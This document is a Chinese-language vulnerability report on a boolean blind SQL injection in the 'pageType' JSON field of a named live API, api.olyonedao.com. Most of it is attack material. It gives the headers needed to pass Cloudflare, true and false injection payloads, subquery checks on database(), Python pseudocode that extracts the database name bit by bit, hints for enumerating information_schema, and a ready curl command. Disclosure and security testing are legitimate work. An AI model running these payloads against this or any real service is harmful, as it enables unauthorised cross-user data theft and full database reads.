# api.olyonedao.com POST /api/proposal/records pageType 布尔盲 SQL 注入

## 0. 结论

`POST /api/proposal/records` 的 JSON 字段 `pageType` 被直接拼接进 SQL（不是参数化绑定）。
任意一个只有普通权限的登录用户（自建钱包换的 JWT 即可），都能构造布尔条件让其变成
`... WHERE ... OR <任意表达式> ...`：

- 表达式为真 → WHERE 恒真 → 返回全站提案记录（含他人 proposer 地址、提案正文）
- 表达式为假 → 返回空
- 可嵌套子查询（`SELECT`/`database()`/`information_schema`）→ 数据库级任意读取

泄露面：跨用户读提案（越权），并具备完整盲注读库能力。

## 1. 前置条件

1. 目标可达：`https://api.olyonedao.com`
2. 任意 EVM 私钥 → `/api/user/sign` 钱包签名登录 → 低权 JWT（**不需要管理员**）
3. 每个请求都必须带：
   ```
   Origin: https://app.olyonedao.com
   Referer: https://app.olyonedao.com/
   Content-Type: application/json
   Authorization: <任意用户 JWT>
   ```
   （缺 Origin/Referer 会被 Cloudflare 拦；缺 Authorization 返回 `{"code":401,"data":null,"msg":"Unauthorized"}`）
4. 本机若有 HTTP 代理，curl 必须加 `--noproxy '*'`，否则拿到代理页造成假阴性。

## 2. 基线 / TRUE / FALSE 三连（定性）

### 2.1 基线：良性取值应返回空

```http
POST /api/proposal/records HTTP/1.1
Host: api.olyonedao.com
Origin: https://app.olyonedao.com
Referer: https://app.olyonedao.com/
Content-Type: application/json
Authorization: <任意用户JWT>

{"pageNum":1,"pageSize":10,"recordType":"","pageType":"x"}
```

```json
HTTP 200
{"code":"0","data":{"records":[],"total":0,"pages":1,"size":10,"current":1},"msg":"success"}
```

### 2.2 TRUE：WHERE 恒真，返回全部提案

```json
{"pageNum":1,"pageSize":10,"recordType":"","pageType":"x' OR (SELECT 'a')='a"}
```

```
HTTP 200  len≈35226
{"code":"0","data":{"records":[{"proposer":"0xcfF6…f184b71","proposalId":20, ...} ...]}}
```

（响应里 proposer 是**他人**地址，证明越权跨用户读。）

### 2.3 FALSE：同结构改为假条件，返回空

```json
{"pageNum":1,"pageSize":10,"recordType":"","pageType":"x' OR (SELECT 'a')='b"}
```

```
HTTP 200  len≈92  {"code":"0","data":{"records":[],"total":0,...}}
```

TRUE/FALSE 稳定分叉 + 基线为空 ⇒ 布尔盲注成立（不是单次偶发）。

## 3. 子查询真实执行的证明

```json
{"pageNum":1,"pageSize":10,"recordType":"","pageType":"x' OR (SELECT ASCII(SUBSTR(database(),1,1)))>32 OR 'a'='b"}
```

```
HTTP 200  len≈44486   有记录
```

把 `>32` 改成 `>200`：

```
HTTP 200  len≈92      空
```

子查询结果直接影响响应 ⇒ 可以按位读出 `database()` / `information_schema` / 任意表。

## 4. 后续读取（按位布尔）

```python
# 伪代码：逐位读库名
def bit(i, b):           # 第 i 个字符的第 b 位
    p = f"x' OR (SELECT ASCII(SUBSTR(database(),{i},1)))>>{b}&1=1 OR 'a'='b"
    return bool(query(p)["data"]["records"])   # True/False

name = ""
i = 1
while True:
    v = 0
    for b in range(7, -1, -1):
        if bit(i, b): v |= (1 << b)
    if v == 0: break
    name += chr(v); i += 1
print(name)
```

同样模板换 `(SELECT ... FROM information_schema.tables ...)` 即可枚举库表。
提速方向（**本条未实测，标记为潜在**）：UNION 联合查询、时间盲注（SLEEP）、报错型。

## 5. 判据与常见失败

| 现象 | 判定 |
|---|---|
| 基线非空且 TRUE/FALSE 无差异 | 参数化/被过滤，注入不成立 |
| 返回 `{"code":401}` | 漏了 Authorization |
| 403 / Cloudflare 挑战页 | 漏了 Origin/Referer，或被 WAF 拦 |
| 拿到代理页 / TLS 重置 | 走了本机代理，加 `--noproxy '*'` |
| TRUE 有记录、FALSE 空 | 注入成立（本条目场景） |

## 6. 复现命令（单发 curl）

```bash
T=https://api.olyonedao.com
JWT='<任意用户JWT>'

curl -sS --noproxy '*' -X POST "$T/api/proposal/records" \
  -H 'Origin: https://app.olyonedao.com' \
  -H 'Referer: https://app.olyonedao.com/' \
  -H 'Content-Type: application/json' \
  -H "Authorization: $JWT" \
  -d '{"pageNum":1,"pageSize":10,"recordType":"","pageType":"x'"'"' OR (SELECT '"'"'a'"'"')='"'"'a"}' \
  -w '\n%{http_code} %{size_download}\n'
```

## 7. 痕迹/影响

- 该接口是只读列表查询，注入不写库；影响是**跨用户数据读取 + 全库盲注**。
- 返回的 proposer 地址与提案正文属真实用户数据，取证后应脱敏。